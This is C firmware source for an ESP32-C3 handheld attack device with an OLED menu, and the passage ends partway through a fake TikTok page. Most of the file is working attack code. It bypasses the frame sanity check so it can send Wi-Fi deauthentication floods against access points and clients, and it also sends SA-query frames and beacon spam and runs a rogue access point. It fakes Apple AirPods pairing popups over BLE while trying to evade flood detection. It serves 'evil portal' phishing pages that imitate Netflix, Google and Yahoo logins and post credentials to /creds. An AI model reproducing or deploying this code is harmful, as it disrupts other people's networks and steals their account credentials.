/*
 * ns-net — ESP32-C3 SuperMini
 * BTN: GPIO0=DOWN  GPIO1=SEL  GPIO2=UP
 * OLED 0.96" I2C  SDA=8 SCL=9
 * FOR USE ON YOUR OWN NETWORKS ONLY.
 */

#include <math.h>
#include <string.h>
#include <stdlib.h>
#include <stdio.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/semphr.h"
#include "esp_wifi.h"
#include "esp_wifi_types.h"
#include "esp_event.h"
#include "esp_system.h"
#include "esp_random.h"
#include "esp_netif.h"
#include "esp_http_server.h"
#include "nvs_flash.h"
#include "driver/gpio.h"
#include "driver/i2c.h"
#include "lwip/sockets.h"
#include "esp_bt.h"
#include "esp_gap_ble_api.h"
#include "esp_bt_main.h"

/* Bypass IDF raw frame check for deauth */
int ieee80211_raw_frame_sanity_check(int32_t a, int32_t b, int32_t c) {
    (void)a; (void)b; (void)c;
    return 0;
}

#define SDA_PIN     8
#define SCL_PIN     9
#define BTN_DOWN    GPIO_NUM_0
#define BTN_SEL     GPIO_NUM_1
#define BTN_UP      GPIO_NUM_2
#define DEBOUNCE_MS 60
#define IDLE_MS     20000

#define MAX_APS     20
#define MAX_CLIENTS 12
#define SSID_LEN    33

/* ═══ SSD1306 ═══ */
static uint8_t obuf[1024];
static uint8_t pages_dirty[8];

static void i2c_send(uint8_t *d,size_t n){
    i2c_cmd_handle_t h=i2c_cmd_link_create();
    i2c_master_start(h);
    i2c_master_write_byte(h,(0x3C<<1)|I2C_MASTER_WRITE,1);
    i2c_master_write(h,d,n,1);
    i2c_master_stop(h);
    i2c_master_cmd_begin(I2C_NUM_0,h,pdMS_TO_TICKS(100));
    i2c_cmd_link_delete(h);
}
static void ocmd(uint8_t c){uint8_t b[2]={0x00,c};i2c_send(b,2);}
static void oled_init(void){
    i2c_config_t cfg={
        .mode=I2C_MODE_MASTER,.sda_io_num=SDA_PIN,.scl_io_num=SCL_PIN,
        .sda_pullup_en=GPIO_PULLUP_ENABLE,.scl_pullup_en=GPIO_PULLUP_ENABLE,
        .master.clk_speed=1000000,
    };
    i2c_param_config(I2C_NUM_0,&cfg);
    i2c_driver_install(I2C_NUM_0,I2C_MODE_MASTER,0,0,0);
    vTaskDelay(pdMS_TO_TICKS(5));
    uint8_t s[]={0xAE,0xD5,0x80,0xA8,0x3F,0xD3,0x00,0x40,
                 0x8D,0x14,0x20,0x00,0xA1,0xC8,0xDA,0x12,
                 0x81,0xCF,0xD9,0xF1,0xDB,0x40,0xA4,0xA6,0xAF};
    for(int i=0;i<(int)sizeof(s);i++) ocmd(s[i]);
    memset(obuf,0,1024);
    for(int i=0;i<8;i++) pages_dirty[i]=1;
}
static void oled_flush(void){
    uint8_t p[17]; p[0]=0x40;
    for(int pg=0;pg<8;pg++){
        if(!pages_dirty[pg]) continue;
        ocmd(0x21); ocmd(0); ocmd(127);
        ocmd(0x22); ocmd(pg); ocmd(pg);
        int base=pg*128;
        for(int i=0;i<128;i+=16){
            memcpy(p+1,obuf+base+i,16);
            i2c_send(p,17);
        }
        pages_dirty[pg]=0;
    }
}
static void oled_clear(void){
    for(int i=0;i<1024;i++){
        if(obuf[i]){
            obuf[i]=0;
            pages_dirty[i/128]=1;
        }
    }
}
static void opx(int x,int y,uint8_t v){
    if(x<0||x>127||y<0||y>63)return;
    int pg=y/8;
    uint8_t m=1<<(y%8);
    uint8_t *p=&obuf[pg*128+x];
    uint8_t old=*p;
    if(v) *p|=m;
    else  *p&=~m;
    if(*p!=old) pages_dirty[pg]=1;
}
static void ohline(int y){for(int i=0;i<128;i++)opx(i,y,1);}
static void orect(int x,int y,int w,int h,uint8_t v){
    for(int i=x;i<x+w;i++)for(int j=y;j<y+h;j++)opx(i,j,v);
}

/* ═══ FONT ═══ */
static const uint8_t F5[][5]={
{0,0,0,0,0},{0,0,95,0,0},{0,7,0,7,0},{20,127,20,127,20},
{36,42,127,42,18},{35,19,8,100,98},{54,73,85,34,80},{0,5,3,0,0},
{0,28,34,65,0},{0,65,34,28,0},{8,42,28,42,8},{8,8,62,8,8},
{0,80,48,0,0},{8,8,8,8,8},{0,96,96,0,0},{32,16,8,4,2},
{62,81,73,69,62},{0,66,127,64,0},{66,97,81,73,70},{33,65,69,75,49},
{24,20,18,127,16},{39,69,69,69,57},{60,74,73,73,48},{1,113,9,5,3},
{54,73,73,73,54},{6,73,73,41,30},{0,54,54,0,0},{0,86,54,0,0},
{0,8,20,34,65},{20,20,20,20,20},{65,34,20,8,0},{2,1,81,9,6},
{50,73,121,65,62},{126,17,17,17,126},{127,73,73,73,54},{62,65,65,65,34},
{127,65,65,34,28},{127,73,73,73,65},{127,9,9,9,1},{62,65,73,73,122},
{127,8,8,8,127},{0,65,127,65,0},{32,64,65,63,1},{127,8,20,34,65},
{127,64,64,64,64},{127,2,4,2,127},{127,4,8,16,127},{62,65,65,65,62},
{127,9,9,9,6},{62,65,81,33,94},{127,9,25,41,70},{70,73,73,73,49},
{1,1,127,1,1},{63,64,64,64,63},{31,32,64,32,31},{63,64,56,64,63},
{99,20,8,20,99},{7,8,112,8,7},{97,81,73,69,67},{0,127,65,65,0},
{2,4,8,16,32},{0,65,65,127,0},{4,2,1,2,4},{64,64,64,64,64},
{0,1,2,4,0},{32,84,84,84,120},{127,72,68,68,56},{56,68,68,68,32},
{56,68,68,72,127},{56,84,84,84,24},{8,126,9,1,2},{8,20,84,84,60},
{127,8,4,4,120},{0,68,125,64,0},{32,64,68,61,0},{0,127,16,40,68},
{0,65,127,64,0},{124,4,24,4,120},{124,8,4,4,120},{56,68,68,68,56},
{124,20,20,20,8},{8,20,20,24,124},{124,8,4,4,8},{72,84,84,84,32},
{4,63,68,64,32},{60,64,64,32,124},{28,32,64,32,28},{60,64,48,64,60},
{68,40,16,40,68},{12,80,80,80,60},{68,100,84,76,68},
};
static void ochar_si(int x,int y,char c,int s,bool inv){
    if(c<0x20||c>'z')return;
    const uint8_t *g=F5[c-0x20];
    for(int col=0;col<5;col++)
        for(int row=0;row<7;row++){
            uint8_t v=((g[col]>>row)&1);
            if(inv)v=!v;
            if(v||inv)
                for(int sx=0;sx<s;sx++)
                    for(int sy=0;sy<s;sy++)
                        opx(x+col*s+sx,y+row*s+sy,v);
        }
}
static int ostr_w(const char *s,int sc){int w=0;while(*s++){w+=(5*sc+sc);}return w;}
static void ostr_si(int x,int y,const char *s,int sc,bool inv){
    if(inv){int w=ostr_w(s,sc);orect(x-1,y-1,w+2,7*sc+2,1);}
    while(*s){ochar_si(x,y,*s++,sc,inv);x+=(5*sc+sc);}
}

/* ═══ MATRIX ═══ */
#define MAT_COLS 42
#define MAT_H    64
static uint8_t mat_y[MAT_COLS];
static uint8_t mat_spd[MAT_COLS];
static uint8_t mat_len[MAT_COLS];
static uint8_t mat_chr[MAT_COLS];
static uint8_t mat_mut[MAT_COLS]; /* mutation counter */
static void mat_init(void){
    for(int i=0;i<MAT_COLS;i++){
        mat_y[i]=esp_random()%MAT_H;
        mat_spd[i]=1+(esp_random()%4);
        mat_len[i]=8+(esp_random()%14);
        mat_chr[i]=0x21+(esp_random()%60);
        mat_mut[i]=esp_random()%8;
    }
}
static void mat_step(void){
    for(int i=0;i<MAT_COLS;i++){
        mat_y[i]+=mat_spd[i];
        /* randomly mutate a char in the trail */
        if((esp_random()&7)==0) mat_chr[i]=0x21+(esp_random()%60);
        mat_mut[i]++;
        if(mat_y[i]>MAT_H+mat_len[i]){
            mat_y[i]=0;
            mat_spd[i]=1+(esp_random()%4);
            mat_len[i]=8+(esp_random()%14);
            mat_chr[i]=0x21+(esp_random()%60);
            mat_mut[i]=0;
        }
    }
}
static void mat_draw(void){
    for(int c=0;c<MAT_COLS;c++){
        int x=(c*3)+1;
        if(x+1>=128) continue;
        for(int r=0;r<mat_len[c];r++){
            int y=(int)mat_y[c]-r;
            if(y<0||y>=MAT_H) continue;
            uint8_t g=(mat_chr[c]^(r*17+mat_mut[c]*3));
            if(r==0){
                /* bright head — full 2px wide */
                opx(x,   y, 1);
                opx(x+1, y, 1);
            } else if(r<4){
                /* hot trail */
                opx(x,   y, (g>>0)&1);
                opx(x+1, y, (g>>1)&1);
            } else if(r<9){
                /* mid fade — dither by row */
                if(r&1){
                    opx(x,   y, (g>>2)&1);
                    opx(x+1, y, (g>>3)&1);
                }
            } else {
                /* dim tail — sparse */
                if((r+c)%3==0) opx(x, y, (g>>4)&1);
            }
        }
    }
}


/* ═══ BLE SPAM — Apple Continuity pairing popups ═══ */
static bool ble_spam_active=false;
static bool ble_stack_up=false;
static TaskHandle_t ble_task_h=NULL;
static volatile unsigned long ble_pkt_count=0;

static void ble_gap_cb(esp_gap_ble_cb_event_t event, esp_ble_gap_cb_param_t *param){ (void)event; (void)param; }

/* Verified real Apple Proximity Pairing raw manufacturer-data payloads
   (source: SpeastTV/BLE-Payloads, community-captured from real devices) */
static const uint8_t apple_payload_airpods[] =
    {0x07,0x19,0x07,0x02,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00};
static const uint8_t apple_payload_airpods_pro[] =
    {0x07,0x19,0x07,0x0e,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00};
static const uint8_t apple_payload_airpods_max[] =
    {0x07,0x19,0x07,0x0a,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00};
static const uint8_t apple_payload_airpods_2[] =
    {0x07,0x19,0x07,0x0f,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00};
static const uint8_t apple_payload_airpods_3[] =
    {0x07,0x19,0x07,0x13,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00};

static const uint8_t *apple_payloads[] = {
    apple_payload_airpods,
    apple_payload_airpods_pro,
    apple_payload_airpods_max,
    apple_payload_airpods_2,
    apple_payload_airpods_3,
};
static const int apple_payload_lens[] = { 23,23,23,23,23 };
#define N_APPLE_MODELS (sizeof(apple_payloads)/sizeof(apple_payloads[0]))

static void build_apple_payload(uint8_t *out, int *outlen, int idx){
    out[0]=0x4C; out[1]=0x00; /* Apple company ID, missing before */
    memcpy(&out[2], apple_payloads[idx], apple_payload_lens[idx]);
    *outlen = apple_payload_lens[idx] + 2;
}

static void ble_spam_task(void *arg){
    if(!ble_stack_up){
        esp_bt_controller_config_t bt_cfg = BT_CONTROLLER_INIT_CONFIG_DEFAULT();
        esp_bt_controller_init(&bt_cfg);
        esp_bt_controller_enable(ESP_BT_MODE_BLE);
        esp_bluedroid_init();
        esp_bluedroid_enable();
        esp_ble_gap_register_callback(ble_gap_cb);
        ble_stack_up=true;
    }

    esp_ble_adv_params_t adv_params = {
        .adv_int_min = 0x20,
        .adv_int_max = 0x40,
        .adv_type = ADV_TYPE_NONCONN_IND,
        .own_addr_type = BLE_ADDR_TYPE_RANDOM,
        .channel_map = ADV_CHNL_ALL,
        .adv_filter_policy = ADV_FILTER_ALLOW_SCAN_ANY_CON_ANY,
    };

    uint8_t adv_data[31];
    uint8_t payload[24];
    while(ble_spam_active){
        esp_bd_addr_t rnd_addr;
        for(int i=0;i<6;i++) rnd_addr[i]=esp_random()&0xFF;
        rnd_addr[0] |= 0xC0;
        esp_ble_gap_set_rand_addr(rnd_addr);

        int model_idx = esp_random()%N_APPLE_MODELS;
        int plen=0;
        build_apple_payload(payload,&plen,model_idx);

        int len=0;
        adv_data[len++]=2; adv_data[len++]=0x01; adv_data[len++]=0x06;
        adv_data[len++]=plen+1;
        adv_data[len++]=0xFF;
        memcpy(&adv_data[len], payload, plen);
        len += plen;

        esp_ble_gap_config_adv_data_raw(adv_data, len);
        vTaskDelay(pdMS_TO_TICKS(50));
        esp_ble_gap_start_advertising(&adv_params);
        vTaskDelay(pdMS_TO_TICKS(2000)); /* advertise for 2s, like a real device would */
        esp_ble_gap_stop_advertising();
        vTaskDelay(pdMS_TO_TICKS(1500)); /* pause between devices, avoid flood-detection */
        ble_pkt_count++;
    }
    ble_task_h=NULL;
    vTaskDelete(NULL);
}

static void start_ble_spam(void){
    if(ble_spam_active) return;
    ble_spam_active=true;
    xTaskCreate(ble_spam_task,"blespam",4096,NULL,5,&ble_task_h);
}
static void stop_ble_spam(void){
    ble_spam_active=false;
}

/* ═══ WHEEL ═══ */
static float sel_anim=0.0f;
static int   sel_idx=0;
static float anim_from=0.0f;
static float anim_to=0.0f;
static uint32_t anim_start_ms=0;
static bool  anim_active=false;
#define ANIM_DURATION_MS 550

static void draw_wheel(const char **items,int count,const char *title){
    /* title left, counter right */
    ostr_si(2,1,title,1,false);
    char buf[16]; snprintf(buf,sizeof(buf),"%d/%d",sel_idx+1,count);
    ostr_si(128-strlen(buf)*6-2,1,buf,1,false);
    
    float anim = sel_anim;
    for(int i=0;i<count;i++){
        float rel = (float)i - anim;
        if(rel < -2.8f || rel > 2.8f) continue;

        float dist = fabsf(rel);
        bool is_sel = (dist < 0.45f);

        /* perspective: selected=center, others shrink toward edges */
        float scale = 1.0f - dist * 0.18f;
        if(scale < 0.5f) scale = 0.5f;
        int y = 32 + (int)(rel * 16.0f);
        if(y < 10 || y > 58) continue;

        if(is_sel){
            /* full-width highlight bar */
            orect(0, y-5, 128, 17, 1);
            /* chevrons */
            opx(2,y+2,1); opx(3,y+1,1); opx(3,y+3,1);
            opx(124,y+2,1); opx(123,y+1,1); opx(123,y+3,1);
            char selbuf[11];
            snprintf(selbuf,sizeof(selbuf),"%.9s",items[i]);
            int w=strlen(selbuf)*12;
            int x=(128-w)/2; if(x<8) x=8;
            ostr_si(x,y-3,selbuf,2,true);
        } else {
            /* fade unselected by distance */
            char tmp[22]; snprintf(tmp,sizeof(tmp),"%.18s",items[i]);
            int w=strlen(tmp)*6;
            /* indent items by distance for depth effect */
            int indent=(int)(dist*dist*8.0f);
            int x=(128-w)/2;
            if(x<8+indent) x=8+indent;
            /* only draw if dist<2 to keep it clean */
            if(dist<2.0f) ostr_si(x,y-3,tmp,1,false);
            /* small dot markers near selected */
            if(dist<1.5f){
                int dy=y-3+3;
                opx(4,dy,1); opx(123,dy,1);
            }
        }
    }
}

static void draw_list(const char **items,int count,const char *title){
    ostr_si(2,0,title,1,false);
    int start=sel_idx-2;
    if(start<0) start=0;
    if(start>count-5) start=(count>5)?count-5:0;
    for(int i=0;i<5 && start+i<count;i++){
        int idx=start+i;
        int y=12+i*10;
        char lbuf[24];
        snprintf(lbuf, sizeof(lbuf), "%.20s", items[idx]);
        if(idx==sel_idx){
            orect(0,y-1,128,9,1);
            ostr_si(4,y,lbuf,1,true);
        } else {
            ostr_si(4,y,lbuf,1,false);
        }
    }
    char buf[24]; snprintf(buf,sizeof(buf),"%d/%d",sel_idx+1,count);
    ostr_si(98,0,buf,1,false);
}

/* ═══ WIFI ═══ */
typedef struct {
    char    ssid[SSID_LEN];
    uint8_t bssid[6];
    uint8_t ch;
    int8_t  rssi;
    wifi_auth_mode_t authmode;
    uint8_t pmf;
} ap_t;
typedef struct {
    uint8_t mac[6];
    int8_t  rssi;
    wifi_auth_mode_t authmode;
    uint8_t pmf;
    char    name[12];
} client_t;

static ap_t  aps[MAX_APS];
static int   ap_count=0;
static client_t clients[MAX_CLIENTS];
static int   client_count=0;
static SemaphoreHandle_t wifi_mtx;

static esp_netif_t *ap_netif = NULL;
static volatile bool dns_run = false;
static TaskHandle_t dns_h = NULL;
static void promisc_rx(void *buf, wifi_promiscuous_pkt_type_t type) { (void)buf; (void)type; }

static uint8_t deauth_pkt[26]={
    0xC0,0x00,0x3A,0x01,
    0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,
    0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x00,
    0x07,0x00
};
static uint8_t beacon_pkt[200];
static int     beacon_len=0;
static void build_beacon(const char *ssid,const uint8_t *bssid,uint8_t ch){
    int i=0;
    beacon_pkt[i++]=0x80;beacon_pkt[i++]=0x00;
    beacon_pkt[i++]=0x00;beacon_pkt[i++]=0x00;
    for(int j=0;j<6;j++) beacon_pkt[i++]=0xFF;
    for(int j=0;j<6;j++) beacon_pkt[i++]=bssid[j];
    for(int j=0;j<6;j++) beacon_pkt[i++]=bssid[j];
    beacon_pkt[i++]=0;beacon_pkt[i++]=0;
    for(int j=0;j<8;j++) beacon_pkt[i++]=0;
    beacon_pkt[i++]=0x64;beacon_pkt[i++]=0x00;
    beacon_pkt[i++]=0x01;beacon_pkt[i++]=0x04;
    uint8_t sl=(uint8_t)strlen(ssid);
    beacon_pkt[i++]=0x00;beacon_pkt[i++]=sl;
    memcpy(beacon_pkt+i,ssid,sl);i+=sl;
    beacon_pkt[i++]=0x01;beacon_pkt[i++]=0x08;
    beacon_pkt[i++]=0x82;beacon_pkt[i++]=0x84;beacon_pkt[i++]=0x8B;beacon_pkt[i++]=0x96;
    beacon_pkt[i++]=0x24;beacon_pkt[i++]=0x30;beacon_pkt[i++]=0x48;beacon_pkt[i++]=0x6C;
    beacon_pkt[i++]=0x03;beacon_pkt[i++]=0x01;beacon_pkt[i++]=ch;
    beacon_pkt[i++]=0x32;beacon_pkt[i++]=0x04;beacon_pkt[i++]=0x0C;
    beacon_pkt[i++]=0x12;beacon_pkt[i++]=0x18;beacon_pkt[i++]=0x60;
    beacon_pkt[i++]=0x07;beacon_pkt[i++]=0x06;
    beacon_pkt[i++]=0x55;beacon_pkt[i++]=0x53;beacon_pkt[i++]=0x20;
    beacon_pkt[i++]=0x01;beacon_pkt[i++]=0x0B;beacon_pkt[i++]=0x1E;
    beacon_len=i;
}
static const char *funny_base[]={
    "FBI Surveillance Van","Not A Virus","Definitely Not FBI",
    "Pretty Fly For A WiFi","Get Your Own WiFi","Abraham Linksys",
    "Bill Wi The Science Fi","Martin Router King","Wu-Tang LAN",
    "Silence Of The LANs","The LAN Before Time","No More Mr WiFi",
    "Lord Of The Pings","404 Network Unavailable","dElEtE tHiS",
    "Mom Use This One","The Promised LAN","Hidden Network",
};
#define N_FUNNY (sizeof(funny_base)/sizeof(funny_base[0]))
static char funny_buf[36];
static const char *make_funny_ssid(uint32_t idx){
    const char *base=funny_base[idx%N_FUNNY];
    char c1='A'+(esp_random()%26);
    char c2='0'+(esp_random()%10);
    snprintf(funny_buf,sizeof(funny_buf),"%.28s-%c%c",base,c1,c2);
    return funny_buf;
}

static const char *oui_name(const uint8_t *m){
    static const struct {uint8_t oui[3]; const char *name;} tbl[]={
        {{0x00,0x03,0x93},"iPhone"},   {{0x00,0x17,0xF2},"iPhone"},
        {{0x3C,0x2E,0xFF},"iPhone"},   {{0x8C,0x8E,0xF2},"iPhone"},
        {{0x00,0x12,0xFB},"Samsung"},  {{0x34,0x23,0xBA},"Samsung"},
        {{0x8C,0x71,0xF8},"Samsung"},  {{0xCC,0x07,0xAB},"Samsung"},
        {{0x00,0x1A,0x11},"Google"},   {{0xF4,0xF5,0xD8},"Google"},
        {{0x00,0x25,0x00},"Apple"},    {{0x00,0x1B,0x63},"Apple"},
        {{0x00,0x26,0xBB},"Intel"},    {{0x00,0x1B,0x21},"Intel"},
        {{0xB8,0x27,0xEB},"RPi"},      {{0xDC,0xA6,0x32},"RPi"},
        {{0x00,0x1E,0xA9},"Nintendo"}, {{0x00,0x09,0xBF},"Nintendo"},
        {{0x00,0x1E,0xAE},"Amazon"},   {{0x74,0xC2,0x46},"Amazon"}
    };
    for(int i=0;i<(int)(sizeof(tbl)/sizeof(tbl[0]));i++)
        if(memcmp(m,tbl[i].oui,3)==0) return tbl[i].name;
    return NULL;
}

typedef enum { ATK_NONE=0, ATK_DEAUTH_AP, ATK_SA_QUERY, ATK_DEAUTH_CLIENT, ATK_DEAUTH_ALL, ATK_BEACON_SPAM, ATK_ROGUE_AP } atk_t;
static atk_t   atk_mode=ATK_NONE;
static volatile bool atk_active=false;
static volatile uint32_t atk_sent=0;
static int     atk_ap=0;
static int     atk_client=0;
static int     atk_all_idx=0;
static uint32_t beacon_idx=0;

static void send_deauth_bcast(int ap){
    esp_wifi_set_channel(aps[ap].ch,WIFI_SECOND_CHAN_NONE);
    vTaskDelay(pdMS_TO_TICKS(3));
    memcpy(deauth_pkt+4,(uint8_t[]){0xFF,0xFF,0xFF,0xFF,0xFF,0xFF},6);
    memcpy(deauth_pkt+10,aps[ap].bssid,6);
    memcpy(deauth_pkt+16,aps[ap].bssid,6);
    for(int j=0;j<32;j++){
        esp_err_t e=esp_wifi_80211_tx(WIFI_IF_STA,deauth_pkt,sizeof(deauth_pkt),false);
        if(e==ESP_OK) atk_sent++;
        vTaskDelay(pdMS_TO_TICKS(1));
    }
}
static void send_deauth_client(int ap,const uint8_t *mac){
    esp_wifi_set_channel(aps[ap].ch,WIFI_SECOND_CHAN_NONE);
    vTaskDelay(pdMS_TO_TICKS(3));
    
    /* Direction 1: Router to Client (spoofing the AP's MAC) */
    memcpy(deauth_pkt+4,mac,6);             /* DA = Client */
    memcpy(deauth_pkt+10,aps[ap].bssid,6);  /* SA = AP */
    memcpy(deauth_pkt+16,aps[ap].bssid,6);  /* BSSID = AP */
    for(int j=0;j<32;j++){
        esp_err_t e=esp_wifi_80211_tx(WIFI_IF_STA,deauth_pkt,sizeof(deauth_pkt),false);
        if(e==ESP_OK) atk_sent++;
        vTaskDelay(pdMS_TO_TICKS(1));
    }
    
    /* Direction 2: Client to Router (spoofing the Client's MAC) */
    memcpy(deauth_pkt+4,aps[ap].bssid,6);   /* DA = AP */
    memcpy(deauth_pkt+10,mac,6);            /* SA = Client */
    memcpy(deauth_pkt+16,aps[ap].bssid,6);  /* BSSID = AP */
    for(int j=0;j<32;j++){
        esp_err_t e=esp_wifi_80211_tx(WIFI_IF_STA,deauth_pkt,sizeof(deauth_pkt),false);
        if(e==ESP_OK) atk_sent++;
        vTaskDelay(pdMS_TO_TICKS(1));
    }
}

static void attack_task(void *arg){
    while(1){
        if(!atk_active){vTaskDelay(pdMS_TO_TICKS(100));continue;}
        xSemaphoreTake(wifi_mtx,portMAX_DELAY);
        if(atk_mode==ATK_DEAUTH_AP){ esp_wifi_set_promiscuous(true); send_deauth_bcast(atk_ap); }
        else if(atk_mode==ATK_DEAUTH_CLIENT){ esp_wifi_set_promiscuous(true); send_deauth_client(atk_ap,clients[atk_client].mac); }
        else if(atk_mode==ATK_DEAUTH_ALL){
            esp_wifi_set_promiscuous(true);
            if(ap_count>0){ send_deauth_bcast(atk_all_idx); atk_all_idx=(atk_all_idx+1)%ap_count; }
        } else if(atk_mode==ATK_ROGUE_AP){
            /* Send deauths from the AP interface - keeps the AP alive */
            esp_wifi_set_channel(aps[atk_ap].ch,WIFI_SECOND_CHAN_NONE);
            
            memcpy(deauth_pkt+4,(uint8_t[]){0xFF,0xFF,0xFF,0xFF,0xFF,0xFF},6);
            memcpy(deauth_pkt+10,aps[atk_ap].bssid,6);
            memcpy(deauth_pkt+16,aps[atk_ap].bssid,6);
            
            for(int j=0;j<64;j++){
                esp_err_t e = esp_wifi_80211_tx(WIFI_IF_AP, deauth_pkt, sizeof(deauth_pkt), false);
                if(e == ESP_OK) atk_sent++;
                vTaskDelay(pdMS_TO_TICKS(2));
            }
            vTaskDelay(pdMS_TO_TICKS(10));
            
        } else if(atk_mode==ATK_SA_QUERY){
            esp_wifi_set_promiscuous(true);
            esp_wifi_set_channel(aps[atk_ap].ch,WIFI_SECOND_CHAN_NONE);
            vTaskDelay(pdMS_TO_TICKS(2));
            uint8_t pkt[26]={0xC0,0x00,0x3A,0x01,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0x07,0x00};
            memcpy(pkt+10,aps[atk_ap].bssid,6);
            memcpy(pkt+16,aps[atk_ap].bssid,6);
            for(int j=0;j<32;j++){ esp_err_t e=esp_wifi_80211_tx(WIFI_IF_STA,pkt,26,false); if(e==ESP_OK) atk_sent++; vTaskDelay(pdMS_TO_TICKS(2)); }
            pkt[0]=0xA0; pkt[24]=0x08;
            for(int j=0;j<32;j++){ esp_err_t e=esp_wifi_80211_tx(WIFI_IF_STA,pkt,26,false); if(e==ESP_OK) atk_sent++; vTaskDelay(pdMS_TO_TICKS(2)); }
        } else if(atk_mode==ATK_BEACON_SPAM){
            esp_wifi_set_promiscuous(true);
            static const uint8_t chans[]={1,6,11,3,9,2,7,4,10,5,8};
            static int ch_idx=0;
            esp_wifi_set_max_tx_power(84); 
            esp_wifi_set_channel(chans[ch_idx],WIFI_SECOND_CHAN_NONE);
            vTaskDelay(pdMS_TO_TICKS(2));
            for(int b=0;b<50;b++){
                uint8_t fb[6]; fb[0]=0x02;
                for(int j=1;j<6;j++) fb[j]=esp_random()&0xFF;
                const char *name=make_funny_ssid(beacon_idx++);
                build_beacon(name,fb,chans[ch_idx]);
                esp_err_t e=esp_wifi_80211_tx(WIFI_IF_STA,beacon_pkt,beacon_len,false);
                if(e==ESP_OK) atk_sent++;
                vTaskDelay(pdMS_TO_TICKS(2));
            }
            ch_idx=(ch_idx+1)%11;
            vTaskDelay(pdMS_TO_TICKS(30));
        }
        xSemaphoreGive(wifi_mtx);
        vTaskDelay(pdMS_TO_TICKS(40));
    }
}

/* EVIL PORTAL PAGES */
static const char *page_netflix =
"<!DOCTYPE html><html><head><meta name=viewport content='width=device-width,initial-scale=1'><title>Netflix</title><style>"
"body{margin:0;font-family:'Helvetica Neue',Arial,sans-serif;background:#000;color:#fff}"
".banner{background:#000;padding:20px 0;text-align:center}.logo{font-size:42px;font-weight:900;color:#e50914;letter-spacing:-3px}"
".box{background:rgba(0,0,0,0.75);max-width:400px;margin:40px auto;padding:40px;border-radius:4px}"
"h1{font-size:28px;margin:0 0 24px;font-weight:700}input{width:100%;box-sizing:border-box;padding:16px;margin-bottom:16px;background:#333;border:0;border-radius:4px;color:#fff;font-size:16px}"
".btn{width:100%;padding:16px;background:#e50914;border:0;border-radius:4px;color:#fff;font-size:16px;font-weight:700;cursor:pointer}"
"</style></head><body><div class=banner><div class=logo>NETFLIX</div></div>"
"<div class=box><h1>Sign In</h1><form method=POST action=/creds><input name=email placeholder='Email or phone number' required><input name=pass type=password placeholder='Password' required>"
"<button class=btn type=submit>Sign In</button></form></div></body></html>";
static const char *page_google =
"<!DOCTYPE html><html><head><meta name=viewport content='width=device-width,initial-scale=1'><title>Sign in - Google Accounts</title><style>"
"body{margin:0;font-family:'Google Sans',Roboto,Arial,sans-serif;background:#fff;color:#202124;display:flex;align-items:center;justify-content:center;min-height:100vh}"
".card{width:100%;max-width:448px;padding:48px 40px 36px;border:1px solid #dadce0;border-radius:8px;text-align:center}"
".g{font-size:32px;font-weight:500;margin-bottom:16px}.g span:nth-child(1){color:#4285f4}.g span:nth-child(2){color:#ea4335}.g span:nth-child(3){color:#fbbc05}.g span:nth-child(4){color:#4285f4}.g span:nth-child(5){color:#34a853}.g span:nth-child(6){color:#ea4335}"
"h1{font-size:24px;font-weight:400;margin:0 0 32px}input{width:100%;box-sizing:border-box;padding:13px 15px;border:1px solid #dadce0;border-radius:4px;font-size:16px;margin-bottom:24px;outline:none}"
".btn{background:#1a73e8;color:#fff;border:0;padding:10px 24px;border-radius:4px;font-size:14px;font-weight:500;}"
"</style></head><body><div class=card><div class=g><span>G</span><span>o</span><span>o</span><span>g</span><span>l</span><span>e</span></div>"
"<h1>Sign in</h1><form method=POST action=/creds><input name=email type=email placeholder='Email or phone' required><input name=pass type=password placeholder='Enter your password' required>"
"<button class=btn type=submit>Next</button></form></div></body></html>";
static const char *page_yahoo =
"<!DOCTYPE html><html><head><meta name=viewport content='width=device-width,initial-scale=1'><title>Yahoo</title><style>"
"body{margin:0;font-family:'Helvetica Neue',Arial,sans-serif;background:#f0f3f5;min-height:100vh}"
".head{background:#fff;padding:12px 24px;border-bottom:1px solid #e0e4e9}.ylogo{color:#6001d2;font-size:28px;font-weight:900;letter-spacing:-2px}"
".card{background:#fff;max-width:360px;margin:40px auto;padding:32px;border:1px solid #e0e4e9;border-radius:8px;text-align:center}"
"h1{font-size:22px;margin:0 0 8px;color:#232a31}input{width:100%;box-sizing:border-box;padding:14px;border:1px solid #b0b8c1;border-radius:4px;font-size:15px;margin-bottom:12px}"
".btn{width:100%;padding:14px;background:#6001d2;color:#fff;border:0;border-radius:24px;font-size:15px;font-weight:700;}"
"</style></head><body><div class=head><div class=ylogo>yahoo!</div></div><div class=card><h1>Sign in</h1><form method=POST action=/creds>"
"<input name=email placeholder='Yahoo ID or email' required><input name=pass type=password placeholder='Password' required><button class=btn type=submit>Sign in</button></form></div></body></html>";
static const char *page_tiktok =
"<!DOCTYPE html><html><head><meta name=viewport content='width=device-width,initial-scale=1'><title>TikTok</title><style>"
"body{margin:0;font-family:ProximaNova,Arial,sans-serif;background:#fff;color:#161823;display:flex;align-items:center;justify-content:center;min-height:100vh}"
".card{width:100%;max-width:380px;padding:32px;text-align:center}.logo{font-size:40px;font-weight:900;letter-spacing:-2px;margin-bottom:32px}"
".logo span:nth-child(1){color:#fe2c55}.logo span:nth-child(2){color:#25f4ee}.logo span:nth-child(3){color:#000}"
"h1{font-size:20px;font-weight:700;margin:0 0 24px}input{width:100%;box-sizing:border-box;padding:12px;border:1px solid #c9ccd1;border-radius:4px;font-size:15px;margin-bottom:12px;outline:none}"
".btn{width:100%;padding:14px;background:#fe2c55;color:#fff;border:0;border-radius:4px;font-size:15px;font-weight:600;margin-top:8px}"
